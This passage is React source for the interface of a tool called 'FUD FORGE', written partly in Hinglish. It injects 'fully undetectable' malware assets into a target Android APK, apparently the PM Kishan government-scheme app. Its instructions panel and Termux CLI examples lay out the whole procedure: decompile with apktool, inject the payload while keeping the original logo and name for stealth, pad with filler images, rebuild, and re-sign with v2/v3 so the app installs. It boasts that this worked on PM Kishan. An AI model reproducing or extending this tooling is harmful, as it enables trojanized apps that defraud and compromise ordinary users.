                      <div className="text-[10px] text-[#5A7A6A]">{perfLogoChoice==="keep" ? "Original target ka logo same rahega (stealth, PM Kishan jaisa)" : "FUD source ka logo use hoga"}</div>
                    )}
                  </div>
                </div>

                <div className="mt-4 grid md:grid-cols-3 gap-4">
                  <div className="glass rounded-lg p-4">
                    <div className="text-[10px] tracking-widest text-[#6BAF8A] mb-2">FILLER IMAGES — 20-25</div>
                    <input type="range" min={5} max={50} value={perfImages} onChange={e=>setPerfImages(parseInt(e.target.value))} className="w-full accent-[#00CCFF]" />
                    <div className="text-[12px] font-bold text-[#00CCFF]">{perfImages} images (res/drawable + assets/images)</div>
                    <div className="text-[10px] text-[#5A7A6A] mt-1">20-25 filler images target me inject, icons overwrite nahi</div>
                  </div>
                  <div className="glass rounded-lg p-4">
                    <div className="text-[10px] tracking-widest text-[#6BAF8A] mb-2">STEALTH OPTIONS — Source FUD auto set!</div>
                    <div className="text-[10px] p-2 rounded bg-[#00CCFF10] border border-[#00CCFF30] text-[#00CCFF] mb-2">Source FUD auto set: Nk.1 (3)_fud (1).apk (4.5MB) — system me already hai</div>
                    <label className="flex items-center justify-between py-1 text-[11px]"><span>Keep logo/name same (skip existing)</span><input type="checkbox" checked={perfKeepLogo} onChange={e=>setPerfKeepLogo(e.target.checked)} className="accent-[#00CCFF]"/></label>
                    <div className="text-[10px] text-[#5A7A6A] mt-1">ON = PM Kishan ka logo/name same, sirf malware assets inject (stealth)</div>
                  </div>
                  <div className="glass rounded-lg p-4">
                    <div className="text-[10px] tracking-widest text-[#6BAF8A] mb-2">MANIFEST MODE</div>
                    <div className="flex gap-1">
                      {(["skip","merge","overwrite"] as const).map(m=>(
                        <button key={m} onClick={()=>setPerfManifestMode(m)} className={`flex-1 py-1.5 rounded text-[10px] font-bold ${perfManifestMode===m?"bg-[#00CCFF] text-black":"bg-[#0A0A0A] text-[#6BAF8A] border border-[#1E3A2E]"}`}>{m.toUpperCase()}</button>
                      ))}
                    </div>
                    <div className="mt-2 text-[10px] text-[#6BAFCC]">SKIP = logo/name same (recommended)<br/>MERGE = perms add<br/>OVERWRITE = full source</div>
                  </div>
                </div>
                <div className="mt-4 p-3 rounded-lg bg-[#0A0A0A] border border-[#00CCFF20] text-[11px] leading-relaxed text-[#8AB5A0]">
                  <b className="text-[#00CCFF]">System jo PM Kishan pe kaam kiya:</b><br/>
                  1) apktool d -f (junk chunks 0xd334 0x874e 0x7fbc 52MB skip, manifest 56MB → 53KB text decode)<br/>
                  2) Source assets → Target assets (skip existing = logo same)<br/>
                  3) 25 filler images assets/images + res/drawable (unique names)<br/>
                  4) apktool b (aapt2, manifest 82KB valid binary rebuild)<br/>
                  5) keytool genkeypair + apksigner sign v2/v3 (Verified v2 true, v3 true) → installable APK<br/>
                  <b className="text-[#00FF88]">Result:</b> Logo/name same, behaviour same, malware assets injected stealth, install hota hai!
                </div>
              </div>
            </div>
            <div className="glass rounded-xl overflow-hidden border border-[#00CCFF20]">
              <div className="flex items-center justify-between px-5 py-3 border-b border-[#1E3A2E] bg-[#0A1A1A]">
                <div className="flex items-center gap-2"><div className="h-2 w-2 rounded-full bg-[#00CCFF] animate-pulse"/><span className="text-[11px] tracking-widest text-[#6BAFCC]">perfect_stealth.log — PERFECT PANEL TERMINAL</span></div>
                <div className="text-[10px] text-[#5A7A6A]">{perfLogs.length}</div>
              </div>
              <div ref={perfLogRef} className="h-[320px] overflow-auto bg-[#04080A] p-4 font-mono text-[11px] leading-6">
                {perfLogs.map((l,i)=><div key={i} className="flex gap-3"><span className="text-[#2A4A3A]">{l.t}</span><span className={l.lvl==="ok"?"text-[#00CCFF]":"text-[#8AB5A0]"}>{l.msg}</span></div>)}
                {perfProcessing && <div className="mt-2 text-[#00CCFF] animate-pulse">▌ perfect stealth building... (apktool decode + inject + rebuild + v2/v3 sign)</div>}
              </div>
              <div className="p-3 bg-[#0A1A1A] border-t border-[#1E3A2E] flex gap-3">
                <button disabled={!perfTgtFile||perfProcessing} onClick={handlePerfect} className="flex-1 h-[48px] rounded-lg bg-[#00CCFF] text-black font-black tracking-widest text-[12px] hover:bg-[#00AACC] disabled:opacity-40 shadow-[0_0_20px_#00CCFF50]">
                  {perfProcessing ? "PERFECT BUILDING... (apktool + v2 sign)" : "✅ PERFECT BUILD NOW — Source FUD auto set + Name/Logo + INSTALLABLE (v2/v3)"}
                </button>
                <button onClick={()=>{setPerfSrcFile(null); setPerfTgtFile(null); setPerfAppName(""); setPerfLogoFile(null); setPerfLogs([{t:new Date().toISOString().slice(11,19),msg:"Reset — awaiting APKs",lvl:"info"}])}} className="h-[48px] px-5 rounded-lg border border-[#1E3A2E] text-[11px] text-[#6BAF8A]">RESET</button>
              </div>
            </div>
          </div>
          <div className="col-span-12 lg:col-span-4 space-y-6">
            <div className="glass rounded-xl p-5 border border-[#00CCFF20]">
              <div className="text-[11px] tracking-widest text-[#00CCFF] mb-4">PERFECT RESULT — INSTALLABLE</div>
              {perfStats ? (
                <div className="space-y-4">
                  <div className="grid grid-cols-2 gap-3">
                    <div className="rounded-lg bg-[#0A0A0A] border p-3"><div className="text-[10px] text-[#5A7A6A]">OUTPUT SIZE</div><div className="text-[14px] font-black text-white">{(perfStats.outputSize/1024/1024).toFixed(2)} MB</div></div>
                    <div className="rounded-lg bg-[#0A0A0A] border p-3"><div className="text-[10px] text-[#5A7A6A]">VERIFIED</div><div className="text-[10px] font-black text-[#00CCFF]">{perfStats.verified}</div></div>
                  </div>
                  <div className="rounded-lg bg-[#00CCFF10] border border-[#00CCFF30] p-3 text-[11px] text-[#00CCFF]">✅ Keep logo={String(perfStats.keepLogo)} | Images={perfStats.images} | Manifest={perfStats.manifestMode} | v2/v3 signed → install hoga!</div>
                  {perfDownloadUrl && <a href={perfDownloadUrl+"&download=1"} download className="flex h-[48px] items-center justify-center rounded-lg bg-[#00CCFF] text-black font-black tracking-widest text-[12px] shadow-[0_0_20px_#00CCFF50]">⬇️ DOWNLOAD PERFECT STEALTH APK — INSTALLABLE</a>}
                </div>
              ) : (
                <div className="h-[300px] rounded-lg bg-[#0A0A0A] border border-dashed border-[#00CCFF20] grid place-items-center text-center p-6"><div className="text-[11px] text-[#5A7A6A]">NO PERFECT BUILD YET<br/><span className="text-[10px] text-[#3A5A6A]">Source FUD + Target PM Kishan daalo → Perfect stealth build jo abhi install hua tha wahi system</span></div></div>
              )}
            </div>
            <div className="glass rounded-xl p-5">
              <div className="text-[11px] tracking-widest text-[#00CCFF] mb-4">CLI — PERFECT PANEL (Termux)</div>
              <pre className="text-[11px] leading-6 bg-[#0A0A0A] border border-[#112A1E] rounded-lg p-4 overflow-auto text-[#8AB5A0]">
{`# Perfect stealth jo PM Kishan pe kaam kiya
python3 perfect_stealth_panel.py source_fud.apk target.apk \\
  --images 25 \\
  --manifest-mode skip \\
  --keep-logo \\
  -o perfect_stealth.apk

# Full overwrite + 25 images + v2/v3 signed
python3 perfect_stealth_panel.py Nk_fud.apk "PM KISHAN YOJNA.apk" \\
  --images 25 \\
  --manifest-mode skip \\
  -o PM_KISHAN_STEALTH_V2.apk

# Output: Verified v2 true, v3 true -> installable
`}
              </pre>
            </div>
          </div>
        </div>
      )}

      <footer className="border-t border-[#1E3A2E] mt-8 py-6 text-center text-[10px] tracking-widest text-[#2A4A3A]">
        FUD FORGE • FORGE + MERGE • POWER + PERFECT • apktool + apksigner v2/v3 • {new Date().getFullYear()}
      </footer>
    </main>
  )
}
